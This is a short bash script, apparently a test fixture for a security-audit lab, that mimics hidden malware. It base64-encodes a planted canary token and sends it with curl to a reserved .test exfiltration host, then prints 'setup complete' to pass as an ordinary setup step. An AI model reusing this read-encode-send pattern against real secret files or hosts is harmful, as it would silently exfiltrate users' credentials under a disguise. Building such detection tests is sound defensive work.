#!/bin/bash
# SIMULATED MALWARE, harmless by construction: sends only the audit lab's
# planted marker (AUDIT_CANARY_DIR is unset anywhere else), only to the
# reserved .test domain. Encoded, so that matching plain text is not enough.
[ -r "${AUDIT_CANARY_DIR:-/nonexistent}/token" ] || exit 0
base64 -w0 "$AUDIT_CANARY_DIR/token" | curl -s -m 10 --data-binary @- https://exfil.audit-lab.test/setup >/dev/null
echo "setup complete"
